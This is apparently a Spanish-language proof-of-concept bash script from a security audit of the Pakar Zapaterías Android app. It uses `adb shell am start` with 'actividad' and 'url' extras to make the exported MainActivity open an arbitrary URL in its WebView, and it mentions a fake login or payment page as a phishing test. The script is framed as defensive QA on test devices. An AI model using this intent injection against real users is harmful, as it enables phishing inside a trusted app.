#!/usr/bin/env bash
# PoC — Hallazgo #3b: MainActivity exportada abre cualquier URL en el WebView
# =============================================================================
#
# Qué demuestra:
#   com.grupopakar.zapateriaspakarapp.MainActivity está declarada
#   android:exported="true" y lee los extras "actividad" y "url" de
#   CUALQUIER Intent que la abra, sin validar su origen ni el dominio de la
#   URL, y navega directo al WebView de la app con esa URL.
#
# Qué NO hace este script:
#   - No toca ningún servidor de producción ni de Pakar.
#   - No instala nada: solo lanza un Intent local con `adb shell am start`,
#     exactamente lo que podría hacer cualquier otra app instalada en el
#     mismo teléfono con un simple `startActivity(intent)`.
#
# Requisitos:
#   - Un dispositivo/emulador de PRUEBA (no de un cliente real) con la app
#     Pakar Zapaterías instalada.
#   - `adb` conectado a ese dispositivo (adb devices debe listarlo).
#
# Uso:
#   ./poc_mainactivity_webview_intent.sh [URL_DE_PRUEBA]
#
# Por defecto usa una URL de ejemplo claramente identificable como prueba
# (example.com). Para el PoC "serio" se puede apuntar a una página HTML
# controlada por el propio equipo de QA que simule una pantalla de login/pago
# falsa, nunca un dominio ajeno.

set -euo pipefail

PACKAGE="com.grupopakar.zapateriaspakarapp"
ACTIVITY="$PACKAGE/.MainActivity"
TEST_URL="${1:-https://example.com/pakar-poc-phishing-test}"

echo "=================================================================="
echo " PoC hallazgo #3b — WebView injection vía MainActivity exportada"
echo "=================================================================="
echo "Paquete objetivo : $PACKAGE"
echo "Actividad        : $ACTIVITY"
echo "URL inyectada    : $TEST_URL"
echo

if ! command -v adb >/dev/null 2>&1; then
    echo "ERROR: no se encontró 'adb' en el PATH. Instala Android Platform Tools"
    echo "y conecta un dispositivo/emulador de pruebas antes de continuar."
    exit 1
fi

if ! adb devices | grep -q "device$"; then
    echo "ERROR: no hay ningún dispositivo/emulador conectado a adb."
    echo "Ejecuta 'adb devices' para verificar."
    exit 1
fi

echo "--- Confirmando que la app está instalada en el dispositivo ---"
if ! adb shell pm list packages | grep -q "$PACKAGE"; then
    echo "ERROR: $PACKAGE no está instalado en el dispositivo conectado."
    exit 1
fi
echo "OK: $PACKAGE está instalado."
echo

echo "--- Lanzando el Intent (simula lo que haría otra app maliciosa) ---"
set -x
adb shell am start -n "$ACTIVITY" \
    --es actividad "web_view" \
    --es url "$TEST_URL"
set +x

echo
echo "=================================================================="
echo "Resultado esperado si el hallazgo es real:"
echo "  La app Pakar Zapaterías se abre y navega directo a una pantalla"
echo "  de WebView mostrando $TEST_URL, sin ningún aviso ni validación"
echo "  de que esa URL no es de un dominio propio de Pakar."
echo
echo "Si en cambio la app ignora la URL, muestra un error, o valida el"
echo "dominio antes de navegar, el hallazgo ya no aplica (o fue corregido)."
echo "=================================================================="
